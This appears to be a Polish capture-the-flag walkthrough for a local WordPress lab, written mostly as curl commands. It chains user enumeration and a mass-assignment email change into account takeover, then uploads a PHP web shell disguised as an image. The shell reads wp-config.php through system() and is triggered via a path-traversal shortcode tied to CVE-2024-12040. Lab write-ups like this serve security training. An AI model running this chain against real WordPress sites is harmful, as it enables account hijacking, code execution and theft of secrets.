Enumeracja:
```bash
curl 'http://localhost/wp-json/wp/v2/users'
```

Utwórz nowe konto (guest@example.com)

Zauważ 4 endpointy pod http://localhost/wp-json/legacy/v1:
1. http://localhost/wp-json/legacy/v1/get-token
2. http://localhost/wp-json/legacy/v1/change-email
3. http://localhost/wp-json/legacy/v1/mailbox
4. http://localhost/wp-json/legacy/v1/update-avatar

Weź `X-WP-Nonce` z konsoli devtools

Weź jwt:
```bash
curl 'http://localhost/wp-json/legacy/v1/get-token' \
    -b 'wordpress_test_cookie=WP%20Cookie%20check; tk_ai=woo%3ADbyKmd6BLJAXNuVbG7tfVOlW; wp_lang=en_US; wp-settings-time-2=1777818315; wordpress_logged_in_bbfa5b726c6b7a9cf3cda9370be3ee91=guest%7C1779225609%7CRzCkCgKniylvLdXa9Y1NU16bg5zdH0WyPGm9nGpWT2Q%7Cd7d7be87e304f77cbb098d1038aa099e225e9e8795b3220954fcf969a452fa3e; sbjs_migrations=1418474375998%3D1; sbjs_current_add=fd%3D2026-03-27%2009%3A54%3A16%7C%7C%7Cep%3Dhttp%3A%2F%2Flocalhost%2Fwordpress%2F%7C%7C%7Crf%3Dhttp%3A%2F%2Flocalhost%2Fwordpress%2Fwp-admin%2Fplugins.php%3Fplugin_status%3Dall%26paged%3D1%26s; sbjs_first_add=fd%3D2026-03-27%2009%3A54%3A16%7C%7C%7Cep%3Dhttp%3A%2F%2Flocalhost%2Fwordpress%2F%7C%7C%7Crf%3Dhttp%3A%2F%2Flocalhost%2Fwordpress%2Fwp-admin%2Fplugins.php%3Fplugin_status%3Dall%26paged%3D1%26s; sbjs_current=typ%3Dtypein%7C%7C%7Csrc%3D%28direct%29%7C%7C%7Cmdm%3D%28none%29%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29%7C%7C%7Ctrm%3D%28none%29%7C%7C%7Cid%3D%28none%29%7C%7C%7Cplt%3D%28none%29%7C%7C%7Cfmt%3D%28none%29%7C%7C%7Ctct%3D%28none%29; sbjs_first=typ%3Dtypein%7C%7C%7Csrc%3D%28direct%29%7C%7C%7Cmdm%3D%28none%29%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29%7C%7C%7Ctrm%3D%28none%29%7C%7C%7Cid%3D%28none%29%7C%7C%7Cplt%3D%28none%29%7C%7C%7Cfmt%3D%28none%29%7C%7C%7Ctct%3D%28none%29; connect.sid=s%3AlPhiRXAQM0O2_cjLequTFhRwb63bkXYu.5pKF2LduYkhoDcnvWMtD3LjRmzjIJiQyfZMDAd3HcrM; org.cups.sid=99d59a1c6c1dabf0499f5e27ade699d6; sbjs_udata=vst%3D16%7C%7C%7Cuip%3D%28none%29%7C%7C%7Cuag%3DMozilla%2F5.0%20%28X11%3B%20Linux%20x86_64%29%20AppleWebKit%2F537.36%20%28KHTML%2C%20like%20Gecko%29%20Chrome%2F147.0.0.0%20Safari%2F537.36; sbjs_session=pgs%3D4%7C%7C%7Ccpg%3Dhttp%3A%2F%2Flocalhost%2Fwordpress%2Fmy-account%2F' \
    -H 'X-WP-Nonce: 30aaeff568'
```

Zmień swój adres email.

Zmień adres email granta na swój własny (mass assignment):
```bash
curl 'http://localhost/wp-json/legacy/v1/change-email' \
    -b 'wordpress_test_cookie=WP%20Cookie%20check; tk_ai=woo%3ADbyKmd6BLJAXNuVbG7tfVOlW; wp_lang=en_US; wp-settings-time-2=1777818315; wordpress_logged_in_bbfa5b726c6b7a9cf3cda9370be3ee91=guest%7C1779225609%7CRzCkCgKniylvLdXa9Y1NU16bg5zdH0WyPGm9nGpWT2Q%7Cd7d7be87e304f77cbb098d1038aa099e225e9e8795b3220954fcf969a452fa3e; sbjs_migrations=1418474375998%3D1; sbjs_current_add=fd%3D2026-03-27%2009%3A54%3A16%7C%7C%7Cep%3Dhttp%3A%2F%2Flocalhost%2Fwordpress%2F%7C%7C%7Crf%3Dhttp%3A%2F%2Flocalhost%2Fwordpress%2Fwp-admin%2Fplugins.php%3Fplugin_status%3Dall%26paged%3D1%26s; sbjs_first_add=fd%3D2026-03-27%2009%3A54%3A16%7C%7C%7Cep%3Dhttp%3A%2F%2Flocalhost%2Fwordpress%2F%7C%7C%7Crf%3Dhttp%3A%2F%2Flocalhost%2Fwordpress%2Fwp-admin%2Fplugins.php%3Fplugin_status%3Dall%26paged%3D1%26s; sbjs_current=typ%3Dtypein%7C%7C%7Csrc%3D%28direct%29%7C%7C%7Cmdm%3D%28none%29%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29%7C%7C%7Ctrm%3D%28none%29%7C%7C%7Cid%3D%28none%29%7C%7C%7Cplt%3D%28none%29%7C%7C%7Cfmt%3D%28none%29%7C%7C%7Ctct%3D%28none%29; sbjs_first=typ%3Dtypein%7C%7C%7Csrc%3D%28direct%29%7C%7C%7Cmdm%3D%28none%29%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29%7C%7C%7Ctrm%3D%28none%29%7C%7C%7Cid%3D%28none%29%7C%7C%7Cplt%3D%28none%29%7C%7C%7Cfmt%3D%28none%29%7C%7C%7Ctct%3D%28none%29; connect.sid=s%3AlPhiRXAQM0O2_cjLequTFhRwb63bkXYu.5pKF2LduYkhoDcnvWMtD3LjRmzjIJiQyfZMDAd3HcrM; org.cups.sid=99d59a1c6c1dabf0499f5e27ade699d6; sbjs_udata=vst%3D16%7C%7C%7Cuip%3D%28none%29%7C%7C%7Cuag%3DMozilla%2F5.0%20%28X11%3B%20Linux%20x86_64%29%20AppleWebKit%2F537.36%20%28KHTML%2C%20like%20Gecko%29%20Chrome%2F147.0.0.0%20Safari%2F537.36; sbjs_session=pgs%3D11%7C%7C%7Ccpg%3Dhttp%3A%2F%2Flocalhost%2Fwordpress%2Fmy-account%2Fedit-account%2F' \
    -H 'X-WP-Nonce: 30aaeff568' \
    -d 'email=guest@example.com&token=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpZCI6NSwiZW1haWwiOiJndWVzdEBleGFtcGxlLmNvbSJ9.Bn9n6wJ1DXRlYlzw3fQDzh7oxCZZmwHf29LI0XwKKzc&ID=2'
```

Wyślij prośbę o zmianę hasła (http://localhost/my-account/lost-password/) granta.

Kliknij w link do zmiany hasła wysłany na swój adres email

Utwórz nowy plik `payload.png.php`:
```php
<?php
if (!isset($GLOBALS['G'])) {
  $GLOBALS['G'] = 'G';
  echo system('grep -i btsctf /var/www/html/wp-config.php');
}
?>
```

Zuploaduj payload.png.php na serwer:
```bash
curl 'http://localhost/wp-json/legacy/v1/update-avatar' \
    -b 'wordpress_test_cookie=WP%20Cookie%20check; tk_ai=woo%3ADbyKmd6BLJAXNuVbG7tfVOlW; wp_lang=en_US; wordpress_logged_in_bbfa5b726c6b7a9cf3cda9370be3ee91=guest%7C1778190635%7CC2wWAOV6UtWoxdoGz5H6rxDfmqsRl1D3DNWiTs2pZUH%7C780b74d90a478b0fa2807c2ac078bc09417aa9618dbce5644c2636fe5efca867; sbjs_migrations=1418474375998%3D1; sbjs_current_add=fd%3D2026-03-27%2009%3A54%3A16%7C%7C%7Cep%3Dhttp%3A%2F%2Flocalhost%2Fwordpress%2F%7C%7C%7Crf%3Dhttp%3A%2F%2Flocalhost%2Fwordpress%2Fwp-admin%2Fplugins.php%3Fplugin_status%3Dall%26paged%3D1%26s; sbjs_first_add=fd%3D2026-03-27%2009%3A54%3A16%7C%7C%7Cep%3Dhttp%3A%2F%2Flocalhost%2Fwordpress%2F%7C%7C%7Crf%3Dhttp%3A%2F%2Flocalhost%2Fwordpress%2Fwp-admin%2Fplugins.php%3Fplugin_status%3Dall%26paged%3D1%26s; sbjs_current=typ%3Dtypein%7C%7C%7Csrc%3D%28direct%29%7C%7C%7Cmdm%3D%28none%29%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29%7C%7C%7Ctrm%3D%28none%29%7C%7C%7Cid%3D%28none%29%7C%7C%7Cplt%3D%28none%29%7C%7C%7Cfmt%3D%28none%29%7C%7C%7Ctct%3D%28none%29; sbjs_first=typ%3Dtypein%7C%7C%7Csrc%3D%28direct%29%7C%7C%7Cmdm%3D%28none%29%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29%7C%7C%7Ctrm%3D%28none%29%7C%7C%7Cid%3D%28none%29%7C%7C%7Cplt%3D%28none%29%7C%7C%7Cfmt%3D%28none%29%7C%7C%7Ctct%3D%28none%29; connect.sid=s%3AlPhiRXAQM0O2_cjLequTFhRwb63bkXYu.5pKF2LduYkhoDcnvWMtD3LjRmzjIJiQyfZMDAd3HcrM; org.cups.sid=99d59a1c6c1dabf0499f5e27ade699d6; sbjs_udata=vst%3D16%7C%7C%7Cuip%3D%28none%29%7C%7C%7Cuag%3DMozilla%2F5.0%20%28X11%3B%20Linux%20x86_64%29%20AppleWebKit%2F537.36%20%28KHTML%2C%20like%20Gecko%29%20Chrome%2F147.0.0.0%20Safari%2F537.36; sbjs_session=pgs%3D25%7C%7C%7Ccpg%3Dhttp%3A%2F%2Flocalhost%2Fwordpress%2Fmy-account%2F' \
    -F 'token=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpZCI6NSwiZW1haWwiOiJndWVzdEBleGFtcGxlLmNvbSJ9.Bn9n6wJ1DXRlYlzw3fQDzh7oxCZZmwHf29LI0XwKKzc' \
    -F 'avatar=@payload.png.php'
```

Utwórz nowy post z treścią (CVE-2024-12040): `[wcpcsu id="1" theme="../../../../../../../../../../../var/www/html/wp-content/uploads/2026/05/payload.png"]`
